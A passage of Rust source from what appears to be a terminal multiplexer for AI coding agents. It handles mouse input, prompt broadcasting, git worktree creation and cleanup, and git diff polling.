        if r.busy.is_some() {
            return;
        }
        let (id, dir) = (r.agent, r.dir.clone());
        r.status = Some((format!("{}…", op.doing()), true));
        r.busy = Some(op.clone());
        self.run_review_op(id, dir, op);
    }

    fn run_review_op(&mut self, id: u32, dir: PathBuf, op: crate::review::Op) {
        let tx = self.tx.clone();
        let started = std::thread::Builder::new().name("trix-review".into()).spawn(move || {
            let outcome = crate::review::perform(&op, &dir);
            let _ = tx.send(AppEvent::Review(id, op, outcome));
        });
        if started.is_err() {
            if let Some(Modal::Review(r)) = &mut self.modal {
                r.busy = None;
            }
            self.toast("couldn't start git", ToastKind::Bad);
        }
    }

    /// This session's other agents in `tree`, by where they started or where
    /// they are now (a shell that cd'd in). Exited ones too: Enter on one
    /// would start it in a folder that's gone.
    fn others_in(&self, tree: &Path, id: u32) -> Vec<String> {
        let inside = |p: &Path| p.starts_with(tree) || p.canonicalize().is_ok_and(|c| c.starts_with(tree));
        self.agents
            .iter()
            .filter(|a| a.id != id)
            .filter(|a| self.specs.get(&a.id).is_some_and(|s| inside(&s.cwd)) || inside(&a.live_cwd()))
            .map(|a| a.name.clone())
            .collect()
    }

    /// The worktree is done with: close its agent, then remove the folder
    /// and its branch (`git worktree remove` and `branch -d`, never forced).
    fn clean_up_worktree(&mut self) {
        let Some(Modal::Review(r)) = &self.modal else { return };
        let (id, dir) = (r.agent, r.dir.clone());
        let Some(i) = self.index_of(id) else { return };
        let a = &self.agents[i];
        if matches!(a.state, State::Working | State::Blocked | State::Starting) {
            let what = if a.state == State::Blocked { "needs you" } else { "is still working" };
            let why = format!("{} {what}: wait for it, or close it first", a.name);
            if let Some(Modal::Review(r)) = &mut self.modal {
                r.status = Some((why, false));
            }
            return;
        }
        // Removing the folder gives its ports away: not from under anyone.
        let tree = git(&dir, &["rev-parse", "--show-toplevel"]).map_or_else(|| dir.clone(), PathBuf::from);
        let mut here = self.others_in(&tree, id);
        if self.pending_dirs().any(|p| p.starts_with(&tree)) { here.push("pending checkout".into()); }
        // What this session's unanswered restore offer would bring back here.
        let offered: Vec<String> = self.saved_unopened().filter(|a| a.cwd.starts_with(&tree) || a.cwd.canonicalize().is_ok_and(|c| c.starts_with(&tree))).map(|a| a.name.clone()).collect();
        let users = crate::worktree::users(&tree, &here, &offered);
        if !users.is_empty() {
            if let Some(Modal::Review(r)) = &mut self.modal {
                r.status = Some((format!("kept, still in use: {}", users.join("; ")), false));
            }
            return;
        }
        self.modal = None;
        self.close(id);
        self.run_review_op(id, dir, crate::review::Op::Cleanup);
    }

    /// A review's git step came back: say so in the review if it's still
    /// open, or as a toast if not.
    fn review_done(&mut self, id: u32, op: crate::review::Op, outcome: crate::review::Outcome) {
        use crate::review::Op;
        self.dirty = true;
        let name = self.index_of(id).map(|i| self.agents[i].name.clone()).unwrap_or_default();
        let ok = outcome.is_ok();
        let text = match outcome {
            Ok(t) | Err(t) => t,
        };
        if let Some(Modal::Review(r)) = &mut self.modal
            && r.agent == id
        {
            r.busy = None;
            if op == Op::Cleanup && ok {
                // Its folder is gone: nothing left to review.
                self.modal = None;
            } else {
                // A step changes what there is to show (a commit empties the
                // diff, a merge moves the base).
                let _ = r.reload();
                r.status = Some((text.clone(), ok));
                self.hits.review_rows.clear();
                return;
            }
        }
        let text = if name.is_empty() { text } else { format!("{name}: {text}") };
        self.toast(text, if ok { ToastKind::Good } else { ToastKind::Bad });
    }

    fn broadcast(&mut self, text: &str, target: BroadcastTarget) {
        if text.trim().is_empty() {
            return;
        }
        let mut n = 0;
        let reach: Vec<bool> = self.agents.iter().map(|a| self.reaches(a, target)).collect();
        for (a, reach) in self.agents.iter_mut().zip(reach) {
            if !reach {
                continue;
            }
            let mode = *a.term.lock().mode();
            a.submit(input::encode_paste(text, mode));
            n += 1;
        }
        self.toast(format!("sent to {n} agent{}", if n == 1 { "" } else { "s" }), ToastKind::Good);
    }

    fn on_mouse(&mut self, m: MouseEvent) {
        if self.modal.is_some()
            && m.kind == MouseEventKind::Down(MouseButton::Left)
            && let Some(r) = self.hits.esc
            && m.column >= r.x
            && m.column < r.x + r.width
            && m.row >= r.y
            && m.row < r.y + r.height
        {
            self.modal_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE));
            self.dirty = true;
            return;
        }
        if crate::ui::resize_needed(self).is_some() {
            return;
        }
        if let Some(Modal::Menu(menu)) = self.modal {
            self.menu_mouse(menu, m);
            return;
        }
        if matches!(self.modal, Some(Modal::Settings(_))) {
            self.settings_mouse(m);
            return;
        }
        if matches!(self.modal, Some(Modal::Review(_))) {
            self.review_mouse(m);
            return;
        }
        if self.modal.is_some() {
            self.dialog_mouse(m);
            return;
        }
        let (x, y) = (m.column, m.row);
        let inside = |r: &Rect| x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height;
        // An agent's name: its card in the sidebar, or its pane's title.
        // The strip is about the agent it names: click it to go there.
        let named = self.hits.strip.iter().chain(&self.hits.cards).chain(&self.hits.titles).find(|(r, _)| inside(r)).map(|&(_, id)| id);
        match m.kind {
            MouseEventKind::Down(MouseButton::Right) => {
                if let Some(id) = named.or_else(|| self.hits.panes.iter().find(|(r, _)| inside(r)).map(|&(_, id)| id)) {
                    self.open_menu(id, Some((x, y)));
                }
            }
            MouseEventKind::Down(MouseButton::Left) => {
                if let Some(r) = self.hits.update
                    && inside(&r)
                {
                    if self.available_update().is_some() {
                        self.open_update();
                    } else if self.restart_for_update().is_some() {
                        // A changed executable needs a manual relaunch. Show
                        // the effect even in an empty workspace.
                        self.modal = Some(Modal::ConfirmQuit(1));
                        self.dialog_hidden.set(true);
                    }
                    self.dirty = true;
                    return;
                }
                if let Some(&(_, action)) = self.hits.hints.iter().find(|(r, _)| inside(r)) {
                    self.run(action, 0);
                    self.dirty = true;
                    return;
                }
                if let Some(r) = self.hits.new_button
                    && inside(&r)
                {
                    self.open_new();
                    self.dirty = true;
                    return;
                }
                if let Some(r) = self.hits.unselect
                    && inside(&r)
                {
                    self.clear_selection();
                    return;
                }
                // alt+click on a card: in the selection or out, nothing else.
                if m.modifiers.contains(KeyModifiers::ALT)
                    && let Some(&(_, id)) = self.hits.cards.iter().find(|(r, _)| inside(r))
                {
                    self.last_click = None;
                    self.toggle_selected(id);
                    return;
                }
                if let Some(&(_, id)) = self.hits.pins.iter().find(|(r, _)| inside(r)) {
                    self.last_click = None;
                    self.toggle_pin(id);
                    return;
                }
                let diff = self.hits.diffs.borrow().iter().find(|(r, _)| inside(r)).map(|&(_, id)| id);
                if let Some(id) = diff {
                    self.last_click = None;
                    self.open_review(id);
                    return;
                }
                // The strip jumps, and its agent's own title takes its place:
                // a quick second click mustn't read as a double-click there.
                if let Some(&(_, id)) = self.hits.strip.iter().find(|(r, _)| inside(r)) {
                    self.last_click = None;
                    if let Some(i) = self.index_of(id) {
                        self.set_focus(i);
                    }
                    return;
                }
                if let Some(id) = named {
                    let now = Instant::now();
                    let double = self.last_click.is_some_and(|(at, prev, row)| prev == id && row == y && now.duration_since(at) < DOUBLE_CLICK);
                    self.last_click = if double { None } else { Some((now, id, y)) };
                    if double {
                        self.start_rename(id);
                    } else if let Some(i) = self.index_of(id) {
                        self.set_focus(i);
                    }
                    return;
                }
                if let Some(&(r, id)) = self.hits.panes.iter().find(|(r, _)| inside(r))
                    && let Some(i) = self.index_of(id)
                {
                    if i != self.focus {
                        self.set_focus(i);
                    }
                    let a = &self.agents[i];
                    let mut t = a.term.lock();
                    let p = viewport_point(&t, r, x, y);
                    if m.modifiers.contains(KeyModifiers::CONTROL)
                        && let Some(url) = search::link_at(&t, p)
                    {
                        self.drag = None;
                        self.hits.dialog.clear();
                        self.modal = Some(Modal::Link(url, 0));
                        self.dirty = true;
                        return;
                    }
                    t.selection = Some(Selection::new(SelectionType::Simple, p, Side::Left));
                    self.drag = Some(Drag { agent: id, origin: r, moved: false });
                    self.dirty = true;
                }
            }
            MouseEventKind::Drag(MouseButton::Left) => {
                if let Some(d) = &mut self.drag
                    && let Some(i) = self.agents.iter().position(|a| a.id == d.agent)
                {
                    let mut t = self.agents[i].term.lock();
                    let p = viewport_point(&t, d.origin, x, y);
                    if let Some(sel) = &mut t.selection {
                        sel.update(p, Side::Right);
                    }
                    d.moved = true;
                    self.dirty = true;
                }
            }
            MouseEventKind::Up(MouseButton::Left) => {
                if let Some(d) = self.drag.take() {
                    if let Some(i) = self.index_of(d.agent) {
                        let mut t = self.agents[i].term.lock();
                        if d.moved {
                            if let Some(text) = t.selection_to_string().filter(|s| !s.trim().is_empty()) {
                                drop(t);
                                copy_to_clipboard(&self.out, &text);
                                let lines = text.lines().count();
                                self.toast(format!("copied {} line{}", lines, if lines == 1 { "" } else { "s" }), ToastKind::Good);
                                return;
                            }
                        } else {
                            t.selection = None;
                        }
                    }
                    self.dirty = true;
                }
            }
            MouseEventKind::ScrollUp | MouseEventKind::ScrollDown => {
                let up = matches!(m.kind, MouseEventKind::ScrollUp);
                if let Some(&(r, id)) = self.hits.panes.iter().find(|(r, _)| inside(r)) {
                    if let Some(i) = self.index_of(id) {
                        let a = &self.agents[i];
                        let mode = *a.term.lock().mode();
                        if mode.contains(TermMode::ALT_SCREEN) && mode.intersects(TermMode::MOUSE_MODE) {
                            // A full-screen program that reads the mouse
                            // (OpenCode, htop, lazygit) scrolls itself: arrow
                            // keys there would walk its prompt history or list.
                            a.write(input::encode_wheel(up, x.saturating_sub(r.x), y.saturating_sub(r.y), m.modifiers, mode));
                        } else if mode.contains(TermMode::ALT_SCREEN) {
                            let seq: &[u8] = match (up, mode.contains(TermMode::APP_CURSOR)) {
                                (true, true) => b"\x1bOA\x1bOA\x1bOA",
                                (true, false) => b"\x1b[A\x1b[A\x1b[A",
                                (false, true) => b"\x1bOB\x1bOB\x1bOB",
                                (false, false) => b"\x1b[B\x1b[B\x1b[B",
                            };
                            a.write(seq.to_vec());
                        } else {
                            a.term.lock().scroll_display(Scroll::Delta(if up { 3 } else { -3 }));
                        }
                        self.dirty = true;
                    }
                } else if self.hits.cards.iter().any(|(r, _)| inside(r)) && !self.agents.is_empty() {
                    let n = self.agents.len();
                    let next = if up { (self.focus + n - 1) % n } else { (self.focus + 1) % n };
                    self.set_focus(next);
                }
            }
            _ => {}
        }
    }

    /// Stop every agent, and wait until each has. The server exits right
    /// after, and a program that ignores the hang-up (OpenCode 2) would
    /// outlive it. Holders are told to stop theirs, and waited for: they
    /// stop their program the same way, then end.
    pub fn shutdown_all(&mut self) {
        // No notify-send left waiting on a click after `trix kill`.
        self.withdraw_all_notices();
        let pids: Vec<u32> = self.agents.iter().filter(|a| a.hang_up() && a.holder.is_none()).map(|a| a.pid).collect();
        let held: Vec<(u32, u32)> = self.agents.iter().filter_map(|a| a.holder.map(|h| (h, a.pid))).collect();
        crate::platform::stop(&pids, crate::agent::STOP_GRACE);
        crate::holder::see_stopped(&held, crate::agent::HOLDER_GRACE);
    }
}

/// Tab, shift+tab and the arrows on a row of `n` buttons: the button they
/// make active, round at the ends. `None` for any other key.
fn move_button(sel: usize, n: usize, key: KeyCode) -> Option<usize> {
    match key {
        KeyCode::Tab | KeyCode::Right => Some((sel + 1) % n),
        KeyCode::BackTab | KeyCode::Left => Some((sel + n - 1) % n),
        _ => None,
    }
}

/// Whether a broadcast should be typed into this agent. Only Claude and Codex:
/// never a shell or a custom command (the prompt would run as a command), and
/// never an agent sitting on a prompt (by its state, or by what its screen shows):
/// the trailing Enter would answer it — e.g. approve a pending `rm -rf`.
/// Starting agents may be on a "trust this folder?" dialog, so skip those too.
/// A name of only digits would be taken for an agent's number (`trix close 2`).
pub fn only_digits(name: &str) -> bool {
    !name.is_empty() && name.chars().all(|c| c.is_ascii_digit())
}

pub fn broadcast_reaches(a: &Agent, target: BroadcastTarget) -> bool {
    if !a.kind.takes_prompts() {
        return false;
    }
    let by_state = match target {
        BroadcastTarget::All | BroadcastTarget::Selected => matches!(a.state, State::Idle | State::Working | State::Done),
        BroadcastTarget::Waiting => matches!(a.state, State::Idle | State::Done),
    };
    // The state can lag behind the screen: a permission dialog is up before
    // its hook arrives. The trailing Enter would answer it, so look too.
    by_state && !a.screen_live_prompt()
}

fn viewport_point<T>(t: &alacritty_terminal::term::Term<T>, r: Rect, x: u16, y: u16) -> Point {
    let col = x.saturating_sub(r.x).min(r.width.saturating_sub(1)) as usize;
    let row = y.saturating_sub(r.y).min(r.height.saturating_sub(1)) as i32;
    let offset = t.grid().display_offset() as i32;
    Point::new(Line(row - offset), Column(col))
}

fn clone_spec(s: &Spawn) -> Spawn {
    Spawn {
        kind: s.kind,
        name: s.name.clone(),
        cwd: s.cwd.clone(),
        command: s.command.clone(),
        prompt: s.prompt.clone(),
        branch_note: s.branch_note.clone(),
        resume: s.resume.clone(),
        fork: s.fork,
        runtime: s.runtime.clone(),
    }
}

/// A folder for one test app's settings, which nothing else uses.
fn test_dir() -> PathBuf {
    static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
    let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    std::env::temp_dir().join(format!("trix-test-{}-{n}", std::process::id()))
}

pub fn tilde(p: &Path) -> String {
    let home = std::env::var("HOME").unwrap_or_default();
    let s = p.display().to_string();
    let home = home.trim_end_matches('/');
    match s.strip_prefix(home) {
        // Only a whole path component: `/home/al` must not turn `/home/alex` into `~ex`.
        Some(rest) if !home.is_empty() && (rest.is_empty() || rest.starts_with('/')) => format!("~{rest}"),
        _ => s,
    }
}

/// `~` and `~/…` are home; `~user` is left alone rather than guessed at.
pub fn expand(s: &str) -> PathBuf {
    let s = s.trim();
    match s.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => {
            PathBuf::from(format!("{}{}", std::env::var("HOME").unwrap_or_default(), rest))
        }
        _ => PathBuf::from(s),
    }
}

pub fn slug(s: &str) -> String {
    let mut out = String::new();
    for c in s.chars() {
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.' {
            out.push(c.to_ascii_lowercase());
        } else if !out.ends_with('-') {
            out.push('-');
        }
    }
    let out = out.trim_matches('-').to_string();
    if out.is_empty() { "agent".into() } else { out }
}

fn git(dir: &Path, args: &[&str]) -> Option<String> {
    let out = Command::new("git").arg("-C").arg(dir).args(args).stderr(Stdio::null()).output().ok()?;
    out.status.success().then(|| String::from_utf8_lossy(&out.stdout).trim().to_string())
}

/// `base`, or `base-2`, `base-3`… whichever no agent has yet.
/// Why a clone's number was passed over.
#[derive(Clone, Copy, Debug, PartialEq)]
enum Skip {
    /// An agent here has the name.
    Agent,
    /// Its worktree folder or `trix/` branch is still there.
    Leftover,
    /// Another session has an agent in its worktree folder.
    Elsewhere,
}

/// A clone's name: `<family>-N`, the first N from 2 that `taken` has no
/// objection to. What it passed over, and why, goes in `skipped`.
fn clone_name(family: &str, skipped: &mut Vec<(u32, Skip)>, mut taken: impl FnMut(&str) -> Option<Skip>) -> String {
    for n in 2u32.. {
        let name = format!("{family}-{n}");
        match taken(&name) {
            Some(why) => skipped.push((n, why)),
            None => return name,
        }
    }
    unreachable!()
}

/// What the clone's toast says of the numbers it passed over: "trix-2…4
/// are leftover worktrees: `trix worktrees`". `None`: none were.
fn skipped_note(family: &str, skipped: &[(u32, Skip)]) -> Option<String> {
    let mut parts = Vec::new();
    for (why, one, many) in [
        (Skip::Leftover, "is a leftover worktree: `trix worktrees`", "are leftover worktrees: `trix worktrees`"),
        (Skip::Agent, "is an agent here", "are agents here"),
        (Skip::Elsewhere, "is in use in another session", "are in use in another session"),
    ] {
        let ns: Vec<u32> = skipped.iter().filter(|(_, w)| *w == why).map(|(n, _)| *n).collect();
        if ns.is_empty() {
            continue;
        }
        // Runs of numbers: trix-2…4, trix-7.
        let mut runs: Vec<(u32, u32)> = Vec::new();
        for &n in &ns {
            match runs.last_mut() {
                Some((_, to)) if *to + 1 == n => *to = n,
                _ => runs.push((n, n)),
            }
        }
        let names: Vec<String> = runs.iter().map(|&(a, b)| if a == b { format!("{family}-{a}") } else { format!("{family}-{a}…{b}") }).collect();
        parts.push((ns[0], format!("{} {}", names.join(", "), if ns.len() == 1 { one } else { many })));
    }
    // In the order the numbers came.
    parts.sort_by_key(|(first, _)| *first);
    (!parts.is_empty()).then(|| parts.into_iter().map(|(_, p)| p).collect::<Vec<_>>().join("; "))
}

fn folder_name(dir: &Path) -> String {
    dir.file_name().map(|s| slug(&s.to_string_lossy())).unwrap_or_else(|| "agent".into())
}

/// A name not held by an agent or another launch in progress.
fn unique_with(agents: &[Agent], also: &[String], base: &str) -> String {
    let taken = |n: &str| agents.iter().any(|a| a.name == n) || also.iter().any(|a| a == n);
    if !taken(base) {
        return base.to_string();
    }
    (2..).map(|n| format!("{base}-{n}")).find(|n| !taken(n)).unwrap()
}

/// `Planned::launch` for each that's there, a few at a time. Their
/// answers, in the same order.
fn launch_all(exe: &Path, planned: &[Option<&crate::agent::Planned>]) -> Vec<crate::agent::Launched> {
    // Holders mostly wait for their program to start: more than this at once
    // only crowds the programs that are starting.
    const AT_ONCE: usize = 8;
    in_parallel(planned, AT_ONCE, |p| p.and_then(|p| p.launch(exe)))
}

/// CPU-bound terminal work (replaying output and searching history).
fn terminal_threads() -> usize {
    std::thread::available_parallelism().map_or(4, |n| n.get().min(8))
}

/// `f` for each item on up to `at_once` threads including this one.
/// Answers in the items' order.
fn in_parallel<T: Sync, R: Send>(items: &[T], at_once: usize, f: impl Fn(&T) -> R + Sync) -> Vec<R> {
    if items.len() <= 1 || at_once <= 1 {
        return items.iter().map(f).collect();
    }
    let next = std::sync::atomic::AtomicUsize::new(0);
    let answers: Vec<Mutex<Option<R>>> = items.iter().map(|_| Mutex::new(None)).collect();
    std::thread::scope(|s| {
        let work = || loop {
            let i = next.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            let Some(item) = items.get(i) else { break };
            *answers[i].lock().unwrap_or_else(std::sync::PoisonError::into_inner) = Some(f(item));
        };
        for _ in 1..at_once.min(items.len()) {
            // If a thread can't start, the others still finish the queue.
            if std::thread::Builder::new().spawn_scoped(s, work).is_err() {
                break;
            }
        }
        work();
    });
    answers.into_iter().map(|a| a.into_inner().unwrap_or_else(std::sync::PoisonError::into_inner).expect("every item answered")).collect()
}

/// A slug that is also a safe folder and branch name: no `.` or `..`, no
/// leading or trailing dot, no `..` inside, no `.lock` ending.
fn worktree_name(slug: &str) -> String {
    let mut out = String::new();
    for c in slug.chars() {
        if !(c == '.' && out.ends_with('.')) {
            out.push(c);
        }
    }
    let mut out = out.trim_matches('.').to_string();
    while let Some(s) = out.strip_suffix(".lock") {
        out = s.trim_end_matches('.').to_string();
    }
    if out.is_empty() { "agent".into() } else { out }
}

/// The main checkout of the repository `dir` is in, and its git folder.
/// Anchored there even from inside a worktree (the form defaults to the
/// focused agent's folder), so worktrees never nest inside each other.
fn checkout_of(dir: &Path) -> Option<(PathBuf, PathBuf)> {
    let top = PathBuf::from(git(dir, &["rev-parse", "--show-toplevel"])?);
    let common = git(&top, &["rev-parse", "--git-common-dir"]).unwrap_or_else(|| ".git".into());
    let common = if Path::new(&common).is_absolute() { PathBuf::from(common) } else { top.join(common) };
    let root = match common.file_name() {
        Some(n) if n == ".git" => common.parent().map(Path::to_path_buf).unwrap_or(top),
        _ => top,
    };
    Some((root, common))
}

pub fn main_checkout(dir: &Path) -> Option<PathBuf> {
    checkout_of(dir).map(|(root, _)| root)
}

/// Where the worktree called `name` lives in the checkout at `root`.
fn worktree_path(root: &Path, name: &str) -> PathBuf {
    root.join(".trix/worktrees").join(worktree_name(name))
}

fn worktree_target(root: &Path, name: &str) -> (PathBuf, String) {
    (worktree_path(root, name), format!("trix/{}", worktree_name(name)))
}

/// The checkout a planned trix worktree path (`<repo>/.trix/worktrees/<name>`)
/// belongs to, when `<repo>` exists on disk.
fn worktree_repo(path: &Path) -> Option<PathBuf> {
    let dir = path.parent().filter(|p| p.ends_with(".trix/worktrees"))?;
    let repo = dir.parent()?.parent()?;
    repo.is_dir().then(|| repo.to_path_buf())
}

/// Create `<repo>/.trix/worktrees/<name>` on branch `trix/<name>`. The flag
/// is true when an existing worktree (e.g. from an earlier session) was reused.
/// Why the worktree at `path` (on `branch`) can't be reused for a new
/// agent: an agent of another session is in it, or in a folder under it.
/// `pick` ends the message: what to do instead. Blocking: every other
/// session is asked. This session's agents are the caller's to check.
pub fn taken_elsewhere(path: &Path, branch: &str, pick: &str) -> Option<String> {
    let away = crate::worktree::others().agents_in(path);
    let first = away.first()?;
    let more = if away.len() > 1 { format!(" (and {} more)", away.len() - 1) } else { String::new() };
    Some(format!("{branch} is {}'s worktree in {}{more}: {pick}", first.agent, first.at))
}

pub fn make_worktree(dir: &Path, name: &str) -> anyhow::Result<(PathBuf, String, bool)> {
    make_worktree_at(dir, name, None)
}

/// True only when `path` is a live linked git worktree whose toplevel is
/// `path` itself — not a plain leftover folder (where git would walk up to
/// the main checkout) and not a folder with a broken `.git` file.
pub(crate) fn is_git_worktree(path: &Path) -> bool {
    if !path.join(".git").is_file() {
        return false;
    }
    let Some(top) = git(path, &["rev-parse", "--show-toplevel"]) else {
        return false;
    };
    let top = Path::new(&top);
    top == path || matches!((top.canonicalize(), path.canonicalize()), (Ok(a), Ok(b)) if a == b)
}

/// `make_worktree`, a new branch starting at `base` (a commit) rather than
/// the main checkout's HEAD.
fn make_worktree_at(dir: &Path, name: &str, base: Option<&str>) -> anyhow::Result<(PathBuf, String, bool)> {
    let (root, common) = checkout_of(dir).ok_or_else(|| anyhow::anyhow!("not a git repository"))?;
    make_worktree_in(root, common, name, base)
}

fn make_worktree_in(root: PathBuf, common: PathBuf, name: &str, base: Option<&str>) -> anyhow::Result<(PathBuf, String, bool)> {
    let exclude = common.join("info/exclude");
    let existing = std::fs::read_to_string(&exclude).unwrap_or_default();
    if !existing.lines().any(|l| l.trim() == ".trix/") {
        let _ = std::fs::create_dir_all(common.join("info"));
        let _ = std::fs::write(&exclude, format!("{existing}{}.trix/\n", if existing.is_empty() || existing.ends_with('\n') { "" } else { "\n" }));
    }
    let (path, branch) = worktree_target(&root, name);
    if path.exists() {
        if is_git_worktree(&path) {
            return Ok((path, branch, true));
        }
        anyhow::bail!("worktree: {} exists but is not a git worktree — remove it or pick another name", path.display());
    }
    let has_branch = git(&root, &["rev-parse", "--verify", "--quiet", &format!("refs/heads/{branch}")]).is_some();
    let p = path.display().to_string();
    let mut args: Vec<&str> = if has_branch {
        vec!["worktree", "add", &p, &branch]
    } else {
        vec!["worktree", "add", "-b", &branch, &p]
    };
    if let Some(base) = base.filter(|_| !has_branch) {
        args.push(base);
    }
    let out = Command::new("git").arg("-C").arg(&root).args(&args).output()?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        anyhow::bail!("worktree: {}", err.lines().last().unwrap_or("failed"));
    }
    // Locked right away: git then won't remove it, or prune it once its
    // folder is gone, or delete its branch, until X unlocks it. Not with
    // `add --lock --reason`, which needs git 2.33; a lock that fails never
    // stops the worktree being made.
    if let Err(e) = crate::worktree::ensure_locked(&path) {
        eprintln!("trix: couldn't lock the worktree {}: {e}", path.display());
    }
    crate::project::delete::track_tree(&path);
    Ok((path, branch, false))
}

/// Put the uncommitted changes of the checkout at `from` in `to`, a new
/// worktree of the same repo at the same commit: what's staged staged, the
/// rest as it is, and the files git doesn't track yet (not ignored ones).
/// How many files came, and the untracked ones that couldn't (a repo inside
/// it, which git lists as a folder; a file gone meanwhile).
fn copy_changes(from: &Path, to: &Path) -> Result<(usize, Vec<String>), String> {
    use std::io::Write;
    let run = |dir: &Path, args: &[&str], input: Option<&[u8]>| -> Result<Vec<u8>, String> {
        let mut child = Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(args)
            .stdin(if input.is_some() { Stdio::piped() } else { Stdio::null() })
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .map_err(|e| format!("git: {e}"))?;
        if let (Some(data), Some(mut stdin)) = (input, child.stdin.take()) {
            stdin.write_all(data).map_err(|e| format!("git {}: {e}", args[0]))?;
        }
        let out = child.wait_with_output().map_err(|e| format!("git: {e}"))?;
        if !out.status.success() {
            let err = String::from_utf8_lossy(&out.stderr);
            return Err(format!("git {}: {}", args[0], err.lines().last().unwrap_or("failed")));
        }
        Ok(out.stdout)
    };
    const DIFF: [&str; 4] = ["diff", "--binary", "--no-color", "--no-ext-diff"];
    let staged = run(from, &[&DIFF[..], &["--cached"]].concat(), None)?;
    if !staged.is_empty() {
        run(to, &["apply", "--index", "--whitespace=nowarn"], Some(&staged))?;
    }
    let unstaged = run(from, &DIFF, None)?;
    if !unstaged.is_empty() {
        run(to, &["apply", "--whitespace=nowarn"], Some(&unstaged))?;
    }
    let names = |out: Vec<u8>| -> Vec<String> { out.split(|&b| b == 0).filter(|n| !n.is_empty()).map(|n| String::from_utf8_lossy(n).into_owned()).collect() };
    let changed = names(run(from, &["diff", "--name-only", "-z", "--no-renames", "HEAD"], None)?);
    let untracked = names(run(from, &["ls-files", "-z", "--others", "--exclude-standard"], None)?);
    let copy = |rel: &str| -> std::io::Result<()> {
        let (src, dst) = (from.join(rel), to.join(rel));
        let meta = std::fs::symlink_metadata(&src)?;
        if meta.is_dir() {
            return Err(std::io::Error::other("a folder"));
        }
        if let Some(dir) = dst.parent() {
            std::fs::create_dir_all(dir)?;
        }
        if meta.file_type().is_symlink() {
            std::os::unix::fs::symlink(std::fs::read_link(&src)?, &dst)
        } else {
            std::fs::copy(&src, &dst).map(|_| ())
        }
    };
    let skipped: Vec<String> = untracked.iter().filter(|rel| copy(rel).is_err()).cloned().collect();
    Ok((changed.len() + untracked.len() - skipped.len(), skipped))
}

/// A folder's branch, and its diff against HEAD (files, insertions, deletions).
type GitInfo = (Option<String>, Option<(u32, u32, u32)>);

/// What the git watcher looks at: each live agent's folder, and whether
/// anyone is attached to see the result.
#[derive(Default)]
struct GitTargets {
    agents: Vec<(u32, PathBuf)>,
    watched: bool,
}

/// Cache one polling cycle only. Resolve each cwd independently (it could be
/// a submodule), then share the expensive scans by checkout, never by the
/// common git directory shared between linked worktrees.
#[derive(Default)]
struct GitPoll {
    folders: HashMap<PathBuf, GitInfo>,
    checkouts: HashMap<PathBuf, GitInfo>,
}

impl GitPoll {
    fn info(&mut self, dir: &Path) -> GitInfo {
        if let Some(info) = self.folders.get(dir) {
            return info.clone();
        }
        let branch_of = |dir: &Path| {
            let branch = git(dir, &["branch", "--show-current"])?;
            if branch.is_empty() { git(dir, &["rev-parse", "--short", "HEAD"]) } else { Some(branch) }
        };
        let info = match git(dir, &["rev-parse", "--show-toplevel"]) {
            Some(root) => {
                let root = PathBuf::from(root);
                let root = root.canonicalize().unwrap_or(root);
                self.checkouts.entry(root).or_insert_with_key(|top| {
                    let branch = branch_of(top);
                    let diff = branch.as_ref().and_then(|_| diff_at(top));
                    (branch, diff)
                }).clone()
            }
            // Bare repositories have a branch but no working tree to scan.
            None => (branch_of(dir), None),
        };
        self.folders.insert(dir.to_owned(), info.clone());
        info
    }
}

/// Branch and diff of every agent's folder, refreshed every few seconds while
/// someone is attached and less often while not (`trix ls --json` still reads
/// them). Resolve each folder once per poll, scan each checkout once,
/// and send only changes.
fn spawn_git_watcher(targets: Arc<Mutex<GitTargets>>, tx: Sender<AppEvent>) {
    const WATCHED: Duration = Duration::from_secs(3);
    const UNWATCHED: Duration = Duration::from_secs(20);
    std::thread::Builder::new()
        .name("trix-git".into())
        .spawn(move || {
            let mut known: HashMap<u32, GitInfo> = HashMap::new();
            let mut last_run: Option<Instant> = None;
            loop {
                let (agents, watched) = {
                    let t = targets.lock().unwrap();
                    (t.agents.clone(), t.watched)
                };
                let every = if watched { WATCHED } else { UNWATCHED };
                // Look again every second, so attaching speeds it up at once.
                if last_run.is_some_and(|t| t.elapsed() < every) && agents.iter().all(|(id, _)| known.contains_key(id)) {
                    std::thread::sleep(Duration::from_secs(1));
                    continue;
                }
                last_run = Some(Instant::now());
                let mut poll = GitPoll::default();
                for (id, dir) in &agents {
                    let now = poll.info(dir);
                    if known.get(id) != Some(&now) {
                        known.insert(*id, now.clone());
                        if tx.send(AppEvent::Git(*id, now.0, now.1)).is_err() {
                            return;
                        }
                    }
                }
                known.retain(|id, _| agents.iter().any(|(a, _)| a == id));
            }
        })
        .ok();
}

/// The diff against HEAD, as `git diff HEAD --shortstat` counts it (renames
/// too), but read-only. `git diff` rewrites the index whenever files were
/// touched, so every few seconds it would hold `index.lock`, and an agent's
/// own `git add` or `git commit` landing then fails with "index.lock: File
/// exists". `GIT_OPTIONAL_LOCKS=0` doesn't stop `git diff` (git 2.56); plumbing
/// never writes the index of its own repository. But it runs `git status` in
/// each submodule, which refreshes the submodule's index unless told not to:
/// hence the flag, which sets that variable for what it runs.
const DIFF_STAT: &[&str] = &["--no-optional-locks", "diff-index", "-M", "--shortstat", "HEAD"];

/// The files git doesn't track yet, which `DIFF_STAT` never counts though the
/// review shows them. Read-only too.
const UNTRACKED: &[&str] = &["ls-files", "--others", "--exclude-standard", "-z"];

/// How much of the untracked files is read for their lines on each look (it
/// comes every few seconds); past that they're counted, not read.
const UNTRACKED_READ: u64 = 4 << 20;

/// What an agent's card shows for the repository `dir` is in: files changed,
/// lines added, lines removed, against HEAD, untracked files as the review
/// has them. With no HEAD yet (a fresh repository), only untracked files.
fn diff_at(top: &Path) -> Option<(u32, u32, u32)> {
    let (mut files, mut added, removed) = git(top, DIFF_STAT).map(|s| parse_shortstat(&s)).unwrap_or_default();
    let mut budget = UNTRACKED_READ;
    for path in git(top, UNTRACKED)?.split('\0').filter(|p| !p.is_empty()) {
        files += 1;
        let full = top.join(path);
        let len = std::fs::metadata(&full).map_or(0, |m| m.len());
        if len <= budget {
            budget -= len;
